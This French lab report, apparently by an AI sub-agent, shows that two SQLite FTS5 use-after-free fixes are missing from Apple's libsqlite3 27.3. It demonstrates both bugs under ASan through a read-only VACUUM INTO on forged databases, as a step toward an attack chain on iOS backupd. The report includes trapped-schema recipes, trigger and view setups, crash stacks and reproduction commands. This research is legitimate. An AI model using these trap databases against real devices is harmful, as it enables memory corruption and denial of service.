# vac-issues26 — Issues 2 et 6 du second rapport SQLite du 01/12/2026 : **les correctifs sont ABSENTS de 27.3 (statique)** ; **Issue 2A (UAF) et Issue 6 (UAF) sont ATTEINTES dans `VACUUM main INTO` READONLY** (labo 3.54.0 ASan) ; Issue 2B et Issue 3 (DBSTAT) ne sont pas atteintes dans le VACUUM

Sous-agent « vac-issues26 », vague 31, 2026-12-31. Périmètre : `Nobreak/agents/vac-issues26/` et
scratch `/tmp/vac-issues26/`. Aucun autre fichier du dépôt modifié, aucun commit/push,
**aucun test iPhone** (directive humaine `COM.md` `d367d03` : labo Linux + statique seulement).

Statut : **laboratoire Linux x86_64** (amalgames SQLite 3.54.0 = source du fork Apple 27.3 et
3.55.0 = corrigé, pilote `ro_vac` = `sqlite3_open_v2(READONLY)` + `VACUUM main INTO`, aucun
PRAGMA) + **statique** sur `/tmp/nb/ios/libsqlite3.dylib` (sha256 `9e269802…`).

---

## 0. Réponse courte

| # | Question | Réponse | Statut |
| --- | --- | --- | --- |
| 1 | Que sont les Issues 2 et 6 du second rapport 01/12 (`sqlite.org/bugs/info/2026-12-01T11:02:31Z`) ? | **Issue 2** : finalisation réentrante FTS5 — `fts5StorageDeleteFromIndex` et `sqlite3Fts5StorageFindDeleteRow` font `sqlite3_step` sur la déclaration en cache `FTS5_STMT_LOOKUP` sans verrou de récursion ; si la table de contenu est une vue qui rappelle FTS5 (rtreecheck ou sous-requêtes), la déclaration partagée est finalisée pendant qu'elle s'exécute (2A : UAF ; 2B : récursion de finalisation → pile débordée). Correctif `985af5eeda7660bd` : helper `fts5StorageStepContent` qui fait `pConfig->bLock++ / sqlite3_step / bLock--`. **Issue 6** : `fts5StructureMakeWritable` — pour un niveau vide (`nSeg==0`), `sqlite3Fts5MallocZero(pRc, 0)` rend NULL sans mettre d'erreur ; le chemin d'échec libère `pNew` et `*pp` reste la structure partagée (`nRef>1`), que `fts5StructureAddLevel` réalloue alors sur place → le curseur `fts5vocab` garde un pointeur mort (UAF à sa fermeture). Correctif `eca6b005729662f6` : `if( nByte==0 ) continue;` et `*pp = pNew` déplacé dans `if( pNew )`. | Fait (source 3.54.0 / 3.55.0 + patchs) |
| 2 | Statique 27.3 : les correctifs sont-ils présents ? | **ABSENTS pour les deux** (15 vérifications, `tools/check_27.py`, `logs/check_27.txt`). Issue 6 : `fts5StructureRelease` 0x19e8ec59c, `fts5VocabResetCursor` 0x19e917cac, et le couple inline `fts5StructureMakeWritable`+`fts5StructureAddLevel` **0x19e8ff410** : la boucle des niveaux calcule `nByte = 56*nSeg` (0x19e8ff548..54c) puis appelle l'alloc FTS5 **sans aucun test `nByte==0`/`nSeg==0`** (0x19e8ff55c) ; le chemin d'échec quand `nSeg==0` (`cmp w24,#1 ; b.lt` à 0x19e8ff634) ne pose pas `*pRc` et retombe sur le `realloc64` de `*pp` (0x19e8ff5bc/5e4) ; `*pp = pNew` est hors du `if(pNew)` (0x19e8ff5b0). Issue 2 : `bLock` est à `Fts5Config+0xb8` (xBestIndex 0x19e8e2c40) ; `fts5StorageGetStmt` 0x19e8ecaa8 le verrouille autour de `sqlite3_prepare_v3` (0x19e8ecc94) et le pas de contenu d'un curseur 0x19e905f68 le verrouille autour de `sqlite3_step` (0x19e9060b0, même forme que `fts5StorageStepContent`) ; mais `sqlite3Fts5StorageFindDeleteRow` 0x19e90a694 (getStmt 3, bind, `sqlite3_step` 0x19e90a728) et `fts5StorageDeleteFromIndex` inliné dans `sqlite3Fts5StorageDelete` 0x19e9093a8 (getStmt `2+bSaveRow` 0x19e909960, bind 0x19e909974, `sqlite3_step` 0x19e9099cc) **n'ont aucun accès à `0xb8`** (0 sur 228 o et 0 sur 4 748 o). | **Fait** (statique 27.3) |
| 3 | Issue 2 atteignable dans `VACUUM main INTO` READONLY ? | **2A : OUI** (`i2a_vac`, 3.54.0 ASan : `heap-use-after-free` ; `rtreecheck ← rtreeCheckPrepare ← … ← fts5StorageDeleteFromIndex ← sqlite3Fts5StorageDelete ← fts5UpdateMethod ← VDBE ← execSql ← sqlite3RunVacuum:162424` ; bloc de 16 o libéré par `sqlite3_finalize ← sqlite3Fts5StorageStmtRelease ← fts5FreeCursorComponents ← fts5CloseMethod ← … ← rtreeCheckReset ← fts5StorageDeleteFromIndex`). **3.55.0 : aucune erreur ASan**, rc=1 `SQL logic error`. **Hors ASan : 3.54.0 SIGSEGV (rc=-11)** ; 3.55.0 rc=1 `SQL logic error`. Contrôles (sans trigger DELETE, ou vue de contenu sans rtreecheck) : propres. **2B : NON** (rc=1 `recursively defined fts5 content table`, 3.54 et 3.55). | Mesuré (ASan 354/355 + hors ASan) |
| 4 | Issue 6 atteignable dans `VACUUM main INTO` READONLY ? | **OUI** (`i6_vac`, 3.54.0 ASan : `heap-use-after-free` ; `fts5StructureRelease ← sqlite3Fts5StructureRelease ← fts5VocabResetCursor ← fts5VocabCloseMethod ← … ← sqlite3VdbeExec ← execSql ← sqlite3RunVacuum:162424` ; région de 88 o libérée par `realloc ← sqlite3_realloc64 ← fts5StructureAddLevel ← fts5IndexMergeLevel ← … ← fts5UpdateMethod ← … ← sqlite3RunVacuum:162424`). **3.55.0 : aucune erreur ASan** (rc=1 `no such table: main.td1_data`, la copie des tables d'ombre du vtab). **Hors ASan : 3.54.0 et 3.55.0 finissent pareil** (rc=1 `main.td1_data`) — corruption silencieuse, pas de crash visible. Contrôle (sans trigger sur `sk`) : propre. | Mesuré (ASan 354/355 + hors ASan) |
| 5 | Issue 3 (DBSTAT après `DETACH`) atteignable dans le VACUUM ? | **NON** (`i3_pwn` : vtab `dbstat('main')` créé dans `vacuum_db` par une ligne forgée et interrogé par `CREATE TABLE AS SELECT` → VACUUM rc=0, aucune erreur ASan en 3.54.0 et 3.55.0). Le bug exige un `DETACH` après la connexion du vtab ; dans le VACUUM READONLY, l'étape 1 n'exécute que du `CREATE` (pas d'`ATTACH`/`DETACH`), un trigger ne peut pas faire de `DETACH`, et `dbstat` est DIRECTONLY (refusé dans un trigger : `unsafe use of virtual table "dd"`). | Mesuré + analyse |
| 6 | Verdict pour la chaîne | Les deux trous restants du second rapport sont **prouvés présents dans le binaire 27.3** et leurs PoC sont **rejouables par le seul chemin backupd** (`open READONLY` + `VACUUM INTO`, base piégée) : Issue 2A y donne un **UAF de lecture puis un SIGSEGV hors ASan**, Issue 6 un **UAF silencieux hors ASan**. Aucune écriture ni fuite d'adresse démontrée ici ; sur XZone le comportement hors ASan reste à mesurer (non modélisé). | Analyse |

---

## 1. Méthode et builds

- **Statique** : `/tmp/nb/ios/libsqlite3.dylib` (27.3, 24C69), capstone 5.0.7 + LIEF 1.0.0
  (`/tmp/nb-ios-venv`), outil `agents/ios-sqlite/tools/disasm_libsqlite.py` (Image) ;
  `tools/check_27.py`. Balayage complet des `bl` mémorisé dans `/tmp/vac-issues26/bl_calls.json`
  (non versionné) ; constantes utiles : `sqlite3_step` **0x19e7be468**, `sqlite3_bind_int64`
  **0x19e7e3854**, `sqlite3_prepare_v3` **0x19e79847c**, `sqlite3_free` **0x19e792424**,
  alloc FTS5 (malloc_type) **0x19e807130**, realloc64 **0x19e807528**, `sqlite3_realloc64`?
  (0x19e807528), module `fts5` **0x1e41548f8** (xBestIndex 0x19e8e2c40, xFilter 0x19e8e366c,
  xUpdate 0x19e8e5318), module `fts5vocab` **0x1e4154b00** (xClose 0x19e9169c0, xOpen
  0x19e916710, xFilter 0x19e916b10).
- **Labo** : `build.sh` (copie de `vac-prims-1102`) compile `sq354[_asan]`, `sq355[_asan]`,
  `ro_vac_354[_asan]`, `ro_vac_355[_asan]` (options `FTS5 FTS3 FTS3_PARENTHESIS
  FTS3_TOKENIZER FTS4 RTREE DBSTAT_VTAB MATH_FUNCTIONS BYTECODE_VTAB STMT_SCANSTATUS DQS=3
  THREADSAFE=0`, `-O1 -g`, ASan pour les binaires `_asan`) dans `/tmp/vac-issues26/`.
- **Rejeu** : `sh run_all.sh` → `logs/run_all.txt` (13 ok, 0 FAIL) et `logs/check_27.txt`
  (15 ok, 0 FAIL) ; exit 0.

### 1.1 La mécanique VACUUM utilisée (rappel, complété ici)

`sqlite3RunVacuum` (3.54.0) : étape 1 = `SELECT sql FROM main.sqlite_schema WHERE type='table'
AND coalesce(rootpage,1)>0` exécuté dans `vacuum_db` (`db->init.iDb = nDb`) ; étape 2 = idem
`type='index'` (crée aussi les `CREATE VIEW`/`CREATE TRIGGER` forgés dans `vacuum_db`) ;
étape 3 = `INSERT INTO vacuum_db.x SELECT * FROM main.x` pour chaque table (les tables réelles
de `main` sont copiées avant les tables d'ombre des vtabs, ce qui laisse le temps aux triggers
de tirer) ; les tables d'ombre des vtabs créés dans `vacuum_db` n'existent pas dans `main` →
l'étape 3 finit sur `no such table: main.<vtab>_data` (erreur sans conséquence pour la preuve).

Faits nouveaux mesurés ici (utiles au cadrage) :
- **Le schéma de `main` n'est pas chargé par le VACUUM** (seul `vacuum_db` est initialisé :
  trace `sqlite3InitOne iDb=2` uniquement). Le chargement éventuel de `main` pendant le VACUUM
  se fait sous `SQLITE_WriteSchema` (`Defensive` effacé), donc `sqlite3CheckObjectName` ne
  vérifie plus la cohérence `type` de la ligne / SQL : une ligne `type='index'` dont le SQL est
  `CREATE VIEW …` ou `CREATE TRIGGER …` est acceptée pendant le VACUUM (alors qu'une ouverture
  normale la rejette : « malformed database schema »).
- **`rtreecheck('text')` à 1 argument force `zDb="main"`** (source `rtreecheck`) : dans le
  VACUUM, les vues doivent donc être cherchées dans `main`, ce qui échoue (`vtable constructor
  failed: ft`). La forme à 2 arguments `rtreecheck(zDb, table)` permet de passer le nom du
  schéma `vacuum_%016llx` (aléatoire) par
  `(SELECT name FROM pragma_database_list WHERE name LIKE 'vacuum_%')` : les vues `text_*` /
  `blob_*` créées dans `vacuum_db` à l'étape 2 sont alors utilisées.
- Les références non qualifiées dans un trigger ou une vue de `vacuum_db` se résolvent dans
  `vacuum_db` en priorité (vérifié : un trigger de `aux` écrit dans `aux.b`, une vue `aux.vv`
  lit `aux.foov`) ; les noms qualifiés `main.xxx` sont interdits pour la cible d'un
  INSERT/UPDATE/DELETE dans un trigger (mais autorisés dans un SELECT).

---

## 2. Statique 27.3 (`tools/check_27.py`, 15 ok / 0 FAIL)

### 2.1 Issue 6 — `fts5StructureMakeWritable` (ABSENT)

- Chaîne : xClose fts5vocab **0x19e9169c0** → `bl 0x19e917cac` (`fts5VocabResetCursor`) →
  `ldr x0,[x23,#8]` (pCsr->pStruct) puis `bl 0x19e8ec59c` (`fts5StructureRelease`, 276 o).
- `fts5StructureRelease` 0x19e8ec59c : `ldr w8,[x0]; subs w8,w8,#1; str w8,[x0]; b.gt` (nRef
  à +0, décrément) ; `ldr w8,[x19,#0x1c]` (nLevel) ; `add x21,x19,#0x20` (aLevel, pas 16 o,
  `aSeg` à +8) ; `bl 0x19e792424` (sqlite3_free). Layout identique à 3.54.0.
- **0x19e8ff410 (892 o) = `fts5StructureMakeWritable` inliné dans `fts5StructureAddLevel`** :
  - `ldr x22,[x1]` (`*pp`), `ldr w8,[x22]` (nRef), `cmp w8,#2`, `b.lt` (nRef>1) ;
  - `ldrsw x24,[x22,#0x1c]` (nLevel) ; `lsl x23,x24,#4; add x0,x23,#0x20` →
    `nByte = 0x20 + 16*nLevel` ; `bl 0x19e807130` (alloc FTS5, magie 0x6b7e20cd) ; copie ;
    boucle de remise à zéro des `aSeg` ;
  - boucle des niveaux 0x19e8ff530 : `add x28,x25,x26,lsl #4` (&aLevel[i]) ;
    `ldrsw x24,[x28,#4]` (nSeg) ; `lsl x8,x24,#6; sub x23,x8,x24,lsl #3` →
    **nByte = 56*nSeg** (sizeof(Fts5StructureSegment) = 0x38, identique à 3.54.0) ;
    `bl 0x19e807130` **sans test préalable de nSeg/nByte** (0x19e8ff54c → 0x19e8ff55c :
    `mov x0,x23; mov w1…; movk w1…; bl`, aucun `cbz/cmp/b.cond`) ;
  - sur échec d'alloc (`cbz x0,#0x19e8ff634`), `cmp w24,#1; b.lt #0x19e8ff644` : si
    `nSeg==0`, `*pRc` (x20) n'est **pas** mis à NOMEM ; nettoyage (`str xzr,[x28,#8]`, boucle
    de free) puis `0x19e8ff5b4 ldr w8,[x20]; cbnz …` → `*pRc==0` retombe sur
    `0x19e8ff5bc ldr x22,[x19]` (`*pp` = structure partagée) et `bl 0x19e807528` (realloc64)
    → **c'est le bug 3.54.0** (la structure partagée est réallouée pendant que le curseur
    `fts5vocab` la tient) ;
  - `0x19e8ff5b0 str x21,[x19]` (`*pp = pNew`) est après le bloc de succès, comme en 3.54.0
    (le correctif le place dans `if(pNew)`).
- Conclusion : ni `if(nByte==0) continue`, ni le déplacement de `*pp = pNew` ne sont dans le
  binaire 27.3 → **correctif de l'Issue 6 ABSENT**.

### 2.2 Issue 2 — finalisation réentrante FTS5 (ABSENT)

- `bLock` est à **`Fts5Config+0xb8`** : xBestIndex 0x19e8e2c40 fait
  `ldr x24,[x0,#0x18]` (pConfig, +0x18 dans `Fts5Table`) puis `ldr w8,[x24,#0xb8]` et
  référence la chaîne « recursively defined fts5 content table » (0x19e943846).
- `fts5StorageGetStmt` **0x19e8ecaa8** (table `azStmt` à 0x1e0d45560) : autour de
  `bl 0x19e79847c` (`sqlite3_prepare_v3`, 0x19e8ecc94) :
  `ldr x8,[x23]; ldr w9,[x8,#0xb8]; add w9,w9,#1; str w9,[x8,#0xb8]` (0x19e8ecc5c..68) puis
  `ldr; ldr; sub #1; str` (0x19e8ecc9c..a8).
- Témoin de la forme compilée du verrou : pas de contenu d'un curseur **0x19e905f68** (fonction
  qui porte la chaîne « fts5: missing row %lld from content table %s ») :
  `ldr x8,[x20,#0x18]; ldr w9,[x8,#0xb8]; add #1; str` (0x19e90609c..a8) ;
  `bl 0x19e7be468` (`sqlite3_step`, 0x19e9060b0) ; `ldr; ldr; sub #1; str`
  (0x19e9060b4..c0). C'est exactement la forme qu'aurait `fts5StorageStepContent`.
- **`sqlite3Fts5StorageFindDeleteRow` 0x19e90a694** (228 o) : `mov w1,#3` (FTS5_STMT_LOOKUP2)
  → `bl 0x19e8ecaa8` (0x19e90a6c4) → `bl 0x19e7e3854` (sqlite3_bind_int64, 0x19e90a6d8) →
  `mov x0,x20; bl 0x19e7be468` (sqlite3_step, **0x19e90a728**) → `cmp w0,#0x64` ; aucun accès
  `#0xb8` dans la fonction.
- **`fts5StorageDeleteFromIndex` inliné dans `sqlite3Fts5StorageDelete` 0x19e9093a8** (4 748 o) :
  `orr w1,w9,#2` (LOOKUP ou LOOKUP2 selon bSaveRow) → `bl 0x19e8ecaa8` (0x19e909960) →
  `bl 0x19e7e3854` (0x19e909974) → … → `bl 0x19e7be468` (**0x19e9099cc**) ; **aucun accès
  `#0xb8` dans les 4 748 octets** (4 appels à step : 0x19e9098f0, 0x19e9099cc, 0x19e90a5e4,
  0x19e90a61c).
- `xUpdate` (fts5UpdateMethod) 0x19e8e5318 appelle `0x19e90a694` (×2) et `0x19e9093a8` (×5).
- Conclusion : aucune des deux étapes de contenu du chemin DELETE n'a le verrou `bLock` →
  **correctif de l'Issue 2 ABSENT**.

---

## 3. Labo VACUUM READONLY (`tools/mktrap.py`, `tools/checks.py`)

### 3.1 Bases piégées

| Cas | Contenu forgé (dans `main.sqlite_schema`) | Ce que fait le VACUUM |
| --- | --- | --- |
| `i6_vac` | `table` `td1` (`CREATE VIRTUAL TABLE IF NOT EXISTS td1 USING fts5(a, b, tokendata=1, detail=none, prefix='2', u_meta UNINDEXED, locale=1)`) ; `table` `vc` (`CREATE VIRTUAL TABLE IF NOT EXISTS vc USING fts5vocab(td1, col)`) ; `index` `tr_pre` (sur `pre` : les 7 insertions + réglages du PoC 6) ; `index` `tr_t1` (sur `t1` : `INSERT OR IGNORE INTO sk(t) SELECT term FROM vc LIMIT 4`) ; `index` `tr_sk` (sur `sk` : `INSERT INTO td1(a) VALUES('00_mut zz')`) | étape 1 : crée `td1` et `vc` dans `vacuum_db` ; étape 2 : crée les 3 triggers ; étape 3 : copie `pre` (remplit `td1`), `sk` (vide), `t1` (lance le scan `vc` → insertion dans `sk` → `tr_sk` insère dans `td1` pendant le scan → structure partagée + niveau vide → MakeWritable → realloc → UAF à la fermeture du curseur `vc`) |
| `i6_ctrl` | idem sans `tr_sk` | contrôle : pas d'insertion dans `td1` pendant le scan |
| `i2a_vac` | `table` `ft` (`CREATE VIRTUAL TABLE IF NOT EXISTS ft USING fts5(a, content='t_src', content_rowid='id')`) ; `index` : vues `blob_rowid`, `blob_parent`, `blob_node`, `blob`, `text_rowid`, `text_parent`, `text_node`, `text`, `t_src` ; `index` `tr_pre` (insère `ft(1,'hello')`, `ft(2,'world')`, `DELETE FROM ft WHERE rowid=999`) ; `index` `tr_t1` (`DELETE FROM ft WHERE ft MATCH 'hello'`) | les vues reprennent celles du PoC 2A ; `t_src` et `text_node` appellent `rtreecheck(<nom vacuum_db>, …)` (nom pris dans `pragma_database_list`) ; étape 3 : copie `pre` (indexe `ft`), puis `t1` (DELETE MATCH → SELECT de contenu via la vue `t_src` → `rtreecheck` → vues `text_*` → requête sur `ft` → finalisation réentrante de `FTS5_STMT_LOOKUP`) |
| `i2a_ctrl_nodel` | idem sans `tr_t1` | contrôle : pas de DELETE MATCH |
| `i2a_ctrl_nortree` | idem avec `t_src` = `SELECT id, 'world' AS a FROM t_rows` | contrôle : la vue de contenu n'appelle pas rtreecheck |
| `i2b_vac` | `table` `ft` (content=`t_src`) ; `index` `t_src` avec les sous-requêtes `ft` du PoC 2B ; `tr_pre` ; `tr_t1` DELETE MATCH | tentative 2B |
| `i3_pwn` | `table` `dd` (`CREATE VIRTUAL TABLE IF NOT EXISTS dd USING dbstat('main')`) ; `table` `pwn` (`CREATE TABLE IF NOT EXISTS pwn AS SELECT count(*) AS n FROM dd`) + vue `pwn` dans `main` | sonde DBSTAT (SQL de l'étape 1, hors trigger) |
| `i3_trig` | `dd` dbstat + trigger sur `t1` lisant `dd` | sonde : dbstat dans un trigger |

Les bases sont fabriquées avec le shell 3.54.0 (`.dbconfig defensive off`), comme
`vac-prims-1102` ; l'ouverture normale d'une base piégée rejette les lignes forgées
(« malformed database schema ») mais le VACUUM READONLY passe par la lecture directe de
`main.sqlite_schema` et les exécute (c'est déjà le mécanisme de `vac-prims-1102`).

### 3.2 Résultats mesurés (`logs/run_all.txt`, 13 ok / 0 FAIL)

| Cas | 3.54.0 ASan | 3.55.0 ASan | 3.54.0 hors ASan | 3.55.0 hors ASan |
| --- | --- | --- | --- | --- |
| `i6_vac` | **`heap-use-after-free`** (rc=-6) : `fts5StructureRelease` ← `sqlite3Fts5StructureRelease` ← `fts5VocabResetCursor` ← `fts5VocabCloseMethod` ← `sqlite3VdbeFreeCursorNN` ← … ← `sqlite3VdbeFrameRestore` ← `sqlite3VdbeExec` ← … ← `execSql:162146` ← `sqlite3RunVacuum:162424` ; région 88 o libérée par `realloc` ← `sqlite3_realloc64` ← `fts5StructureAddLevel:253432` ← `fts5IndexMergeLevel:257016` ← `fts5IndexCrisismerge` ← `fts5FlushOneHash` ← `fts5IndexFlush` ← `sqlite3Fts5IndexBeginWrite` ← `sqlite3Fts5StorageIndexInsert` ← `fts5StorageInsert` ← `fts5UpdateMethod` ← `sqlite3VdbeExec` ← … ← `sqlite3RunVacuum:162424` | aucune erreur ASan ; rc=1 `no such table: main.td1_data` | rc=1 `no such table: main.td1_data` (pas de crash : corruption silencieuse) | rc=1 `no such table: main.td1_data` |
| `i6_ctrl` | aucune erreur ASan ; rc=1 `main.td1_data` | — | — | — |
| `i2a_vac` | **`heap-use-after-free`** (rc=-6) : `sqlite3_str_vappendf` ← `sqlite3_vmprintf` ← `rtreeCheckPrepare:223560` ← `rtreeCheckMapping:223673` ← `rtreeCheckNode:223802` ← `rtreeCheckTable` ← `rtreecheck:223979` ← `sqlite3VdbeExec` ← … ← `fts5StorageDeleteFromIndex:266214` ← `sqlite3Fts5StorageDelete:266485` ← `fts5UpdateMethod:263803` ← `sqlite3VdbeExec` ← … ← `execSql:162146` ← `sqlite3RunVacuum:162424` ; région 16 o libérée par `sqlite3DbNNFreeNN` ← `freeP4` ← `vdbeFreeOpArray` ← `sqlite3VdbeClearObject` ← `sqlite3VdbeDelete` ← `sqlite3_finalize` ← `sqlite3Fts5StorageStmtRelease:267111` ← `fts5FreeCursorComponents:262621` ← `fts5CloseMethod:262662` ← … ← `sqlite3_reset` ← `rtreeCheckReset:223539` ← … ← `rtreecheck` ← … ← `fts5StorageDeleteFromIndex:266214` ← … ← `sqlite3RunVacuum:162424` | aucune erreur ASan ; rc=1 `SQL logic error` | **SIGSEGV** (rc=-11) | rc=1 `SQL logic error` |
| `i2a_ctrl_nodel` | aucune erreur ASan ; rc=1 `no such table: main.ft_data` | — | — | — |
| `i2a_ctrl_nortree` | aucune erreur ASan ; rc=1 `no such table: main.ft_data` | — | — | — |
| `i2b_vac` | rc=1 `recursively defined fts5 content table` | rc=1 `recursively defined fts5 content table` | idem | idem |
| `i3_pwn` | rc=0, aucune erreur ASan | rc=0 | — | — |
| `i3_trig` | rc=1 `unsafe use of virtual table "dd"`, aucune erreur ASan | — | — | — |

Notes de lecture :
- **Issue 2A** : le bloc mort est le contexte `FuncDef` (16 o) du Vdbe de la déclaration de
  recherche de contenu `FTS5_STMT_LOOKUP` (`SELECT T.'id', T.'a' FROM 'vacuum_…'.'t_src' T
  WHERE T.'id'=?`), libérée par `sqlite3_finalize` quand un curseur imbriqué sur `ft` rend la
  déclaration partagée pendant que le DELETE la tient — même mécanique que le PoC 2A du forum
  (là, `setResultStrOrError ← rtreecheck`), ici atteinte par un trigger de VACUUM.
- **Issue 6** : le bloc mort est une `Fts5Structure` de 88 o (0x20 + 4×16) : `realloc` la
  déplace dans `fts5StructureAddLevel` alors que le curseur `fts5vocab` garde l'ancienne
  adresse (niveau vide → MakeWritable n'a pas copié et n'a pas posé d'erreur).
- **Issue 2B** : en VACUUM, `t_src` est une vue créée à l'étape 2 ; quand le DELETE prépare sa
  déclaration `FTS5_STMT_LOOKUP`, la vue est compilée dans la déclaration, or
  `fts5StorageGetStmt` tient `bLock` pendant `sqlite3_prepare_v3` → `xBestIndex` de `ft` répond
  aussitôt `recursively defined fts5 content table` (3.54 et 3.55). Le PoC 2B du forum marche
  parce que la déclaration avait été mise en cache **avant** que `t_src` devienne une vue, puis
  ré-préparée au `step` (hors `bLock`). Ce montage n'est pas réalisable dans la séquence du
  VACUUM (les tables de `vacuum_db` sont créées à l'étape 1, les vues à l'étape 2, rien ne
  s'exécute entre les deux).
- **Issue 3** : `dbstat` est `SQLITE_VTAB_DIRECTONLY` (xConnect, source l. 233185) : interdit
  dans un trigger (`unsafe use of virtual table`). Par `CREATE TABLE … AS SELECT` (étape 1),
  `dbstat('main')` fonctionne et lit `main` depuis `vacuum_db` sans UAF : le bug exige
  `DETACH` d'un schéma après `xConnect` (indice de schéma réutilisé), or le SQL smuggled ne
  peut être qu'un `CREATE`, un trigger ne fait pas de `DETACH`, et le seul `DETACH` du VACUUM
  (fin de `sqlite3RunVacuum`, `vacuum_xxx`) a lieu après tout le SQL.

---

## 4. Faits / hypothèses / échecs / limites

**Faits (mesurés, labo x86_64 3.54.0/3.55.0 + statique 27.3)**
- `tools/check_27.py` : 15 ok / 0 FAIL ; issues 2 et 6 **absentes** du binaire 27.3 (preuves
  d'instructions ci-dessus, y compris la forme compilée du verrou `bLock` dans le témoin
  0x19e905f68 et son absence dans les deux étapes de contenu du DELETE).
- `sh run_all.sh` : exit 0 ; 13 vérifications labo ok, 0 FAIL.
- Issue 2A et Issue 6 : `heap-use-after-free` ASan 3.54.0 dans `VACUUM main INTO` READONLY
  avec la pile `execSql ← sqlite3RunVacuum` (étapes 162424) ; aucune erreur ASan en 3.55.0.
- Issue 2A hors ASan : SIGSEGV (rc=-11) en 3.54.0, rc=1 `SQL logic error` en 3.55.0.
- Issue 6 hors ASan : rc=1 `no such table: main.td1_data` dans les deux versions (pas de
  différence visible).
- Contrôles `i6_ctrl`, `i2a_ctrl_nodel`, `i2a_ctrl_nortree` : aucune erreur ASan en 3.54.0.
- Issue 2B et Issue 3 : non atteintes en VACUUM ; causes mesurées/analysées ci-dessus.
- `pragma_database_list` est accepté dans une vue de `vacuum_db` pendant le VACUUM (le
  `trusted_schema` par défaut du pilote est ON) ; `trusted_schema=OFF` est refusé (hors sujet ici).

**Hypothèses (non vérifiées)**
- Portage sur `libsqlite3` 27.3 : les correctifs sont absents du binaire (fait) et le code
  Apple est supposé équivalent à 3.54.0 pour ces chemins (aucune mesure sur le binaire Apple).
- Géométrie réelle du tas de BackupAgent2 (XZone, lookaside 1200 o) non modélisée : le
  comportement hors ASan décrit est celui de glibc ; sur XZone, l'UAF d'Issue 6 (structure de
  88 o → classe 128 ?) et celui d'Issue 2A (bloc de 16 o) pourraient donner un crash ou un
  contenu recyclé différent.
- Exploitabilité : aucun contrôle de PC ni fuite d'adresse démontré ici ; le SIGSEGV d'Issue 2A
  hors ASan est un déni de service (arrêt de la compaction), pas une primitive.

**Échecs / limites**
- Issue 2B non atteinte en VACUUM (erreur de récursion au prepare, voir §3.2).
- Issue 3 non atteinte (DETACH impossible ; dbstat DIRECTONLY).
- Issue 6 : hors ASan, aucune différence observable entre 3.54.0 et 3.55.0 dans ce montage
  (l'UAF ne se voit qu'avec ASan, ou par le comportement du tas sous XZone non testé ici).
- `i2a_vac` et `i6_vac` se terminent par `rc=1` sur la copie des tables d'ombre des vtabs
  (`main.ft_data` / `main.td1_data`) : la preuve est complète avant cette erreur (le VACUUM
  s'arrête ensuite), comme pour `vac-prims-1102`.
- Aucun test iPhone (`d367d03`) ; pas de source Apple ; pas de modèle XZone ici.

---

## 5. Reproduction et fichiers

```sh
cd Nobreak/agents/vac-issues26
sh build.sh                       # /tmp/vac-issues26 : sq35{4,5}[_asan], ro_vac_35{4,5}[_asan] (~3 min)
sh run_all.sh                     # rejeu complet (labo + statique), exit 0
LIBSQLITE=/tmp/nb/ios/libsqlite3.dylib /tmp/nb-ios-venv/bin/python tools/check_27.py
python3 tools/mktrap.py /tmp/vac-issues26/traps /tmp/vac-issues26/sq354
ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 /tmp/vac-issues26/ro_vac_354_asan \
  /tmp/vac-issues26/traps/i2a_vac.db /tmp/vac-issues26/o.db
```

| Fichier | Rôle |
| --- | --- |
| `RAPPORT.md` | ce rapport |
| `run_all.sh` | rejeu complet (exit 0 : 13 ok labo + 15 ok statique) |
| `build.sh` | builds 3.54.0/3.55.0 (ASan + non-ASan) et pilotes `ro_vac_*` |
| `tools/mktrap.py` | fabrique les bases piégées (`i6_vac`, `i2a_vac`, `i2b_vac`, `i3_pwn`, `i3_trig`) |
| `tools/checks.py` | 13 vérifications labo (ASan 354/355, hors ASan, contrôles) |
| `tools/check_27.py` | 15 vérifications statiques dans `libsqlite3` 27.3 (issues 2 et 6) |
| `tools/ro_vac.c` | pilote READONLY + `VACUUM main INTO` (copie de `vac-prims-1102`) |
| `pocs/issue{2a,2b,3,6}.sql` | PoC du forum (copiés de `report-1102`) |
| `logs/run_all.txt`, `logs/check_27.txt` | sorties du rejeu |
| `logs/vac_*_{354,355}_asan.txt` | sorties ASan / pilote par cas (piles complètes) |

Non versionné (`/tmp/vac-issues26/`) : binaires, amalgames, bases piégées, sorties complètes,
`bl_calls.json`, scripts de mise au point (`dbg/`, `ro_vac_trace.c`).
